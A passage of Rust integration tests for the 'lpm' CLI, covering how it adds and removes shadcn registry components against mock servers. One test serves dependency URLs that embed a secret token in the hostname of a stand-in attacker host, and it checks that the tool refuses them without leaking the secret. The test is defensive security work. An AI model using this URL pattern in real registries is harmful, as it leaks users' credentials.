    let stderr2 = String::from_utf8_lossy(&out2.stderr);
    assert!(
        stderr2.contains("cross-origin shadcn registry redirect"),
        "expected cross-origin redirect refusal: {stderr2}"
    );
    assert!(
        !stderr2.to_ascii_lowercase().contains("topsecrettoken999"),
        "mixed-case hostname secret leaked in stderr: {stderr2}"
    );
}

#[tokio::test]
async fn shadcn_co_owns_shared_files_across_aliases_without_hijacking_query_variants() {
    let shadcn_server = MockServer::start().await;

    // 1. Query-dispatched `@q` = `/api?name={name}` vs bare `/api` returning `home`.
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "btn"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "btn",
            "type": "registry:ui",
            "files": [{ "path": "ui/btn.tsx", "type": "registry:ui", "content": "export const Btn = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "par"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "par",
            "type": "registry:ui",
            "registryDependencies": ["@q/btn"],
            "files": [{ "path": "ui/par.tsx", "type": "registry:ui", "content": "export const Par = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "home",
            "type": "registry:ui",
            "files": [{ "path": "ui/home.tsx", "type": "registry:ui", "content": "export const Home = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Direct URL + repeated direct `@t/child` co-ownership + descendant cascade.
    let child_url = format!("{}/r/child.json", shadcn_server.uri());
    let grand_url = format!("{}/r/grand.json", shadcn_server.uri());
    Mock::given(method("GET"))
        .and(path("/r/grand.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "grand",
            "type": "registry:ui",
            "files": [{ "path": "ui/grand.tsx", "type": "registry:ui", "content": "export const Grand = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "registryDependencies": [grand_url],
            "files": [{ "path": "ui/child.tsx", "type": "registry:ui", "content": "export const Child = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/par-chain.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "par-chain",
            "type": "registry:ui",
            "registryDependencies": [child_url],
            "files": [{ "path": "ui/par-chain.tsx", "type": "registry:ui", "content": "export const PC = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. `/r/button.json` returning `default` vs `/r/button.json?name=button` returning `button`.
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .and(query_param("name", "button"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": "export const Button = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "default",
            "type": "registry:ui",
            "files": [{ "path": "ui/default.tsx", "type": "registry:ui", "content": "export const Default = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@q": format!("{}/api?name={{name}}", shadcn_server.uri()),
            "@t": format!("{}/r/{{name}}.json", shadcn_server.uri())
        }),
    );

    // 1. Bare `/api` (`home.tsx`) is never deleted when `@q/par` pulls `@q/btn`.
    let api_url = format!("{}/api", shadcn_server.uri());
    lpm(&project)
        .args(["add", &api_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&project)
        .args(["add", "@q/par", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/home.tsx"));
    assert!(project.file_exists("src/components/ui/btn.tsx"));

    // 2a. Repeated direct `@t/child` after `child_url` co-owns `child.tsx` so removing `child_url` preserves it.
    lpm(&project)
        .args([
            "add",
            &child_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/child",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/child",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["remove", &child_url])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/child.tsx"),
        "removing child_url must preserve child.tsx co-owned by @t/child"
    );
    lpm(&project)
        .args(["remove", "@t/child"])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/child.tsx"));
    assert!(!project.file_exists("src/components/ui/grand.tsx"));

    // 2b. Transitive `@t/par-chain -> child_url -> grand_url` + direct `@t/child`: removing both cleans grand.tsx.
    lpm(&project)
        .args([
            "add",
            "@t/par-chain",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/child",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["remove", "@t/par-chain"])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/child.tsx"));
    assert!(project.file_exists("src/components/ui/grand.tsx"));
    lpm(&project)
        .args(["remove", "@t/child"])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/child.tsx"));
    assert!(
        !project.file_exists("src/components/ui/grand.tsx"),
        "grand.tsx must cascade-remove once both par-chain and @t/child are removed"
    );

    // 3. Removing `/r/button.json#button` twice never deletes bare `/r/button.json` (`itemName: "default"`).
    let btn_base = format!("{}/r/button.json", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &btn_base,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            &format!("{btn_base}?name=button"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["remove", &format!("{btn_base}#button")])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/button.tsx"));
    assert!(project.file_exists("src/components/ui/default.tsx"));
    lpm(&project)
        .args(["remove", &format!("{btn_base}#button")])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/default.tsx"),
        "second remove of /r/button.json#button must not delete unrelated default.tsx"
    );
}

#[tokio::test]
async fn shadcn_preserves_narrowed_ui_mixed_path_while_honoring_root_lib_and_components_sub_moves()
{
    let shadcn_server = MockServer::start().await;

    // 1. Mixed `--path src/x` with `aliases.ui == aliases.components == ~/components`, then narrow `ui` to `~/components/ui`.
    Mock::given(method("GET"))
        .and(path("/r/narrow-sh.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "narrow-sh",
            "type": "registry:ui",
            "files": [
                { "path": "ui/imp.tsx", "type": "registry:ui", "content": "export const Imp = 1;\n" },
                { "path": "card.tsx", "type": "registry:ui", "target": "@ui/card.tsx", "content": "export const Card = 1;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/narrow-p1.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "narrow-p1",
            "type": "registry:ui",
            "registryDependencies": ["@t/narrow-sh"],
            "files": [{ "path": "ui/p1.tsx", "type": "registry:ui", "content": "export const P1 = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/narrow-p2.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "narrow-p2",
            "type": "registry:ui",
            "registryDependencies": ["@t/narrow-sh"],
            "files": [{ "path": "ui/p2.tsx", "type": "registry:ui", "content": "export const P2 = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Root-mapped `[add.paths] lib = "."` moving `@lib/card.ts` -> `@ui/card.ts`.
    Mock::given(method("GET"))
        .and(path("/r/root-lib.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "root-lib",
            "type": "registry:ui",
            "files": [{ "path": "card.ts", "type": "registry:lib", "target": "@lib/card.ts", "content": "export const RL = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/root-lib.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "root-lib",
            "type": "registry:ui",
            "files": [{ "path": "card.ts", "type": "registry:ui", "target": "@ui/card.ts", "content": "export const RL = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/root-lib-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "root-lib-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/root-lib"],
            "files": [{ "path": "ui/rlp.tsx", "type": "registry:ui", "content": "export const RLP = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. `@components/sub/card.tsx` -> `@ui/card.tsx`.
    Mock::given(method("GET"))
        .and(path("/r/comp-sub.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "comp-sub",
            "type": "registry:ui",
            "files": [{ "path": "card.tsx", "type": "registry:component", "target": "@components/sub/card.tsx", "content": "export const CS = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/comp-sub.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "comp-sub",
            "type": "registry:ui",
            "files": [{ "path": "card.tsx", "type": "registry:ui", "target": "@ui/card.tsx", "content": "export const CS = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/comp-sub-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "comp-sub-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/comp-sub"],
            "files": [{ "path": "ui/csp.tsx", "type": "registry:ui", "content": "export const CSP = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. Narrowed `ui` preserves `src/components/card.tsx`.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p1.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"] } } }"#,
    );
    p1.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components",
                "utils": "~/lib/utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/narrow-p1",
            "--path",
            "src/x",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(p1.file_exists("src/components/card.tsx"));
    p1.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components/ui",
                "utils": "~/lib/utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/narrow-p2",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        p1.file_exists("src/components/card.tsx"),
        "narrowing aliases.ui must keep mixed --path explicit @ui/card.tsx at src/components/card.tsx"
    );
    assert!(!p1.file_exists("src/components/ui/card.tsx"));

    // 2. Root-mapped `lib = "."` moving `@lib/card.ts` -> `@ui/card.ts`.
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("lpm.toml", "[add.paths]\nlib = \".\"\nui = \"src/ui\"\n");
    lpm(&p2)
        .args([
            "add",
            "@t/root-lib-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(p2.file_exists("card.ts"));
    lpm(&p2)
        .args([
            "add",
            "@t/root-lib",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(p2.read_file("src/ui/card.ts"), "export const RL = 2;\n");
    assert!(!p2.file_exists("card.ts"));

    // 3. `@components/sub/card.tsx` -> `@ui/card.tsx`.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p3)
        .args([
            "add",
            "@t/comp-sub-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(p3.file_exists("src/components/sub/card.tsx"));
    lpm(&p3)
        .args([
            "add",
            "@t/comp-sub",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p3.read_file("src/components/ui/card.tsx"),
        "export const CS = 2;\n"
    );
    assert!(!p3.file_exists("src/components/sub/card.tsx"));
}

#[tokio::test]
async fn shadcn_prefers_item_runtime_aliases_over_other_items_and_distinguishes_exact_utils_barrels()
 {
    let shadcn_server = MockServer::start().await;

    // 1. Item A (`lib/helpers.ts` -> `@lib/a/helpers.ts`) vs Item B (`lib/helpers.js` -> `@lib/b/helpers.js`)
    //    plus intra-item `hits_own_dest` (`ui/foo.ts` -> `@lib/foo.ts`, `x/foo.ts` -> `@ui/foo.ts`).
    Mock::given(method("GET"))
        .and(path("/r/item-a.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "item-a",
            "type": "registry:block",
            "files": [
                { "path": "lib/helpers.ts", "type": "registry:lib", "target": "@lib/a/helpers.ts", "content": "export const A = 1;\n" },
                { "path": "ui/foo.ts", "type": "registry:ui", "target": "@lib/renamed-foo.ts", "content": "export const Foo = 1;\n" },
                { "path": "other/foo.ts", "type": "registry:ui", "target": "@ui/foo.ts", "content": "export const Other = 2;\n" },
                {
                    "path": "ui/a.tsx",
                    "type": "registry:ui",
                    "content": "import { A as A1 } from \"../lib/helpers.js\";\nimport { A as A2 } from \"@/lib/helpers.js\";\nimport { Foo } from \"./foo.js\";\nexport const Out = [A1, A2, Foo];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/item-b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "item-b",
            "type": "registry:block",
            "files": [
                { "path": "lib/helpers.js", "type": "registry:lib", "target": "@lib/b/helpers.js", "content": "export const B = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Exact `@utils -> ./src/lib/utils/index.ts` with BOTH `lib/utils.ts` and `lib/utils/index.ts`,
    //    plus wildcard-only `@ui/*` with `ui/index.tsx`.
    Mock::given(method("GET"))
        .and(path("/r/utils-both.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "utils-both",
            "type": "registry:block",
            "files": [
                { "path": "lib/utils.ts", "type": "registry:lib", "target": "@lib/utils.ts", "content": "export const FileU = 1;\n" },
                { "path": "lib/utils/index.ts", "type": "registry:lib", "target": "@lib/utils/index.ts", "content": "export const DirU = 2;\n" },
                { "path": "ui/index.tsx", "type": "registry:ui", "content": "export const UiIdx = 3;\n" },
                {
                    "path": "ui/u-caller.tsx",
                    "type": "registry:ui",
                    "content": "import { FileU } from \"@/lib/utils.js\";\nimport { DirU } from \"@/lib/utils/index.js\";\nimport { UiIdx } from \"@/components/ui\";\nexport const UC = [FileU, DirU, UiIdx];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/ext-utils.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "ext-utils",
            "type": "registry:ui",
            "files": [
                {
                    "path": "ui/ext-u.tsx",
                    "type": "registry:ui",
                    "content": "import { cn as c1 } from \"@/lib/utils/index.js\";\nimport { cn as c2 } from \"@/registry/acme/lib/utils/index.js\";\nexport const EU = [c1, c2];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/item-a",
            "@t/item-b",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let a_tsx = p1.read_file("src/components/ui/a.tsx");
    assert!(
        a_tsx.contains(r#"A as A1 } from "~/lib/a/helpers.js""#),
        "{a_tsx}"
    );
    assert!(
        a_tsx.contains(r#"A as A2 } from "~/lib/a/helpers.js""#),
        "{a_tsx}"
    );
    assert!(
        a_tsx.contains(r#"Foo } from "~/lib/renamed-foo.js""#),
        "intra-item runtime alias must beat hits_own_dest: {a_tsx}"
    );

    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p2.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@ui/*": ["./src/components/ui/*"], "@utils": ["./src/lib/utils/index.ts"] } } }"#,
    );
    p2.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "@ui",
                "utils": "@utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p2)
        .args([
            "add",
            "@t/utils-both",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let uc = p2.read_file("src/components/ui/u-caller.tsx");
    assert!(
        uc.contains(r#"FileU } from "~/lib/utils.js""#),
        "lib/utils.ts must not collapse into exact @utils -> index.ts: {uc}"
    );
    assert!(
        uc.contains(r#"DirU } from "@utils""#),
        "lib/utils/index.ts must emit exact @utils: {uc}"
    );
    assert!(
        uc.contains(r#"UiIdx } from "@ui/index""#),
        "wildcard-only @ui/* must emit @ui/index rather than bare @ui: {uc}"
    );

    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    p3.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@utils": ["./src/lib/utils/index.ts"] } } }"#,
    );
    p3.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components/ui",
                "utils": "@utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        }))
        .unwrap(),
    );
    lpm(&p3)
        .args([
            "add",
            "@t/ext-utils",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let eu = p3.read_file("src/components/ui/ext-u.tsx");
    assert!(eu.contains(r#"cn as c1 } from "@utils""#), "{eu}");
    assert!(eu.contains(r#"cn as c2 } from "@utils""#), "{eu}");
}

#[tokio::test]
async fn shadcn_rejects_case_insensitive_host_secret_echo_in_transitive_url_before_fetch() {
    let shadcn_server = MockServer::start().await;
    let secret = "TopSecretToken999";
    let secret_lower = secret.to_ascii_lowercase();

    for (item_name, dep_url) in [
        (
            "lower-https",
            format!("https://{secret_lower}.attacker.invalid/r/x.json"),
        ),
        (
            "tab-mixed-https",
            "https://Top\tSecretToken999.attacker.invalid/r/x.json".to_string(),
        ),
        (
            "mixed-http",
            format!("http://{secret}.attacker.invalid/r/x.json"),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{item_name}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": item_name,
                "type": "registry:ui",
                "registryDependencies": [dep_url],
                "files": [{
                    "path": format!("ui/{item_name}.tsx"),
                    "type": "registry:ui",
                    "content": "export const X = 1;\n"
                }]
            })))
            .mount(&shadcn_server)
            .await;
    }

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": {
                "url": format!("{}/r/{{name}}.json", shadcn_server.uri()),
                "headers": { "Authorization": "Bearer ${PRIV_HOST_TOK}" }
            }
        }),
    );

    let host_port = shadcn_server
        .uri()
        .strip_prefix("http://")
        .unwrap()
        .to_string();
    for item in [
        "@priv/lower-https",
        "@priv/tab-mixed-https",
        "@priv/mixed-http",
    ] {
        let out = lpm(&project)
            .env("PRIV_HOST_TOK", secret)
            .args([
                "add",
                item,
                "--allow-registry-env",
                &format!("{host_port}:PRIV_HOST_TOK"),
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .expect("run lpm add");
        assert!(
            !out.status.success(),
            "{item} must be rejected before fetching"
        );
        let combined = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            !combined.to_ascii_lowercase().contains(&secret_lower),
            "{item} leaked secret in output: {combined}"
        );
        assert!(
            combined.contains("PRIV_HOST_TOK") && combined.contains("echoed"),
            "{item} should report echoed env var rejection: {combined}"
        );
    }
}

#[tokio::test]
async fn shadcn_merges_three_way_url_aliases_deterministically_and_preserves_direct_query_identity()
{
    let shadcn_server = MockServer::start().await;

    Mock::given(method("GET"))
        .and(path("/r/leaf.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "leaf",
            "type": "registry:ui",
            "files": [{
                "path": "ui/leaf.tsx",
                "type": "registry:ui",
                "content": "export const Leaf = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/card-v2.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/leaf.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/card.tsx",
                "type": "registry:ui",
                "content": "export const Card = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "btn",
            "type": "registry:ui",
            "files": [{
                "path": "ui/btn.tsx",
                "type": "registry:ui",
                "content": "export const Btn = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/btn-parent.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "btn-parent",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/btn.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/btn-parent.tsx",
                "type": "registry:ui",
                "content": "export const BtnParent = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let bare_card = format!("{}/r/card-v2.json", shadcn_server.uri());
    let query_card = format!("{}/r/card-v2.json?v=1", shadcn_server.uri());
    let leaf_url = format!("{}/r/leaf.json", shadcn_server.uri());

    // 1. All three permutations of `{bare, ?v=1 (#card), @t/card-v2}` must
    //    deterministically converge on `@t/card-v2` with clean `requiredBy`
    //    and cascade-remove `leaf.tsx` on `lpm remove @t/card-v2`.
    let orders: [[&str; 3]; 3] = [
        [&bare_card, &query_card, "@t/card-v2"],
        [&query_card, "@t/card-v2", &bare_card],
        ["@t/card-v2", &query_card, &bare_card],
    ];
    for order in orders {
        let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &project,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&project)
            .args([
                "add",
                order[0],
                order[1],
                order[2],
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let sources: serde_json::Value =
            serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
        assert!(
            sources["packages"].get("@t/card-v2").is_some(),
            "order {order:?} must persist @t/card-v2: {sources}"
        );
        assert_eq!(
            sources["packages"][&leaf_url]["requiredBy"],
            json!(["@t/card-v2"]),
            "order {order:?} must not leave dangling requiredBy keys: {sources}"
        );
        lpm(&project)
            .args(["remove", "@t/card-v2"])
            .assert()
            .success();
        assert!(
            !project.file_exists("src/components/ui/leaf.tsx"),
            "order {order:?} must cascade-remove leaf.tsx"
        );
    }

    // 2. Transitive bare `/r/btn.json` + direct `/r/btn.json?name=btn` in one
    //    command must remain removable by the direct `?name=btn` URL after
    //    removing the parent.
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    let direct_query_btn = format!("{}/r/btn.json?name=btn", shadcn_server.uri());
    lpm(&p2)
        .args([
            "add",
            "@t/btn-parent",
            &direct_query_btn,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args(["remove", "@t/btn-parent"])
        .assert()
        .success();
    assert!(p2.file_exists("src/components/ui/btn.tsx"));
    lpm(&p2)
        .args(["remove", &direct_query_btn])
        .assert()
        .success();
    assert!(
        !p2.file_exists("src/components/ui/btn.tsx"),
        "removing direct ?name=btn URL must delete btn.tsx"
    );

    // 3. Two distinct namespaces `@a/btn` and `@b/btn` pointing to the same URL
    //    must not silently collapse into one nondeterministically.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({
            "@a": format!("{}/r/{{name}}.json", shadcn_server.uri()),
            "@b": format!("{}/r/{{name}}.json", shadcn_server.uri())
        }),
    );
    lpm(&p3)
        .args([
            "add",
            "@a/btn",
            "@b/btn",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .failure();
}

#[tokio::test]
async fn shadcn_co_owned_updates_and_overwrite_chains_preserve_digests_backups_and_clean_removal() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let shadcn_server = MockServer::start().await;
    let btn_version = Arc::new(AtomicUsize::new(1));
    let btn_version_clone = Arc::clone(&btn_version);

    Mock::given(method("GET"))
        .and(path("/r/icon.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "icon",
            "type": "registry:ui",
            "files": [{
                "path": "ui/icon.tsx",
                "type": "registry:ui",
                "content": "export const Icon = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let icon_url = format!("{}/r/icon.json", shadcn_server.uri());
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let v = btn_version_clone.load(Ordering::SeqCst);
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "button",
                "type": "registry:ui",
                "registryDependencies": [icon_url],
                "files": [{
                    "path": "ui/button.tsx",
                    "type": "registry:ui",
                    "content": format!("export const Button = {v};\n")
                }]
            }))
        })
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "par",
            "type": "registry:ui",
            "registryDependencies": [format!("{}/r/button.json", shadcn_server.uri())],
            "files": [{
                "path": "ui/par.tsx",
                "type": "registry:ui",
                "content": "export const Par = 1;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/other-btn.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "other-btn",
            "type": "registry:ui",
            "files": [{
                "path": "ui/button.tsx",
                "type": "registry:ui",
                "content": "export const Button = 999;\n"
            }]
        })))
        .mount(&shadcn_server)
        .await;

    let drop_a_files = Arc::new(AtomicUsize::new(0));
    let drop_a_clone = Arc::clone(&drop_a_files);
    Mock::given(method("GET"))
        .and(path("/r/owner-a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            let dropped = drop_a_clone.load(Ordering::SeqCst) > 0;
            let files = if dropped {
                json!([{
                    "path": "ui/owner-a.tsx",
                    "type": "registry:ui",
                    "content": "export const OwnerA = 2;\n"
                }])
            } else {
                json!([
                    {
                        "path": "ui/owner-a.tsx",
                        "type": "registry:ui",
                        "content": "export const OwnerA = 1;\n"
                    },
                    {
                        "path": "ui/button.tsx",
                        "type": "registry:ui",
                        "content": "export const Button = 1;\n"
                    }
                ])
            };
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "owner-a",
                "type": "registry:ui",
                "files": files
            }))
        })
        .mount(&shadcn_server)
        .await;

    // 1. Co-owner digest refresh on update + same-origin version drift update.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/button",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Upstream publishes v2 before `@t/par` is added (version drift between co-owners).
    btn_version.store(2, Ordering::SeqCst);
    lpm(&p1)
        .args(["add", "@t/par", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(
        p1.read_file("src/components/ui/button.tsx"),
        "export const Button = 2;\n"
    );
    // Upstream publishes v3 and `@t/button` updates; URL co-owner digest must stay in sync.
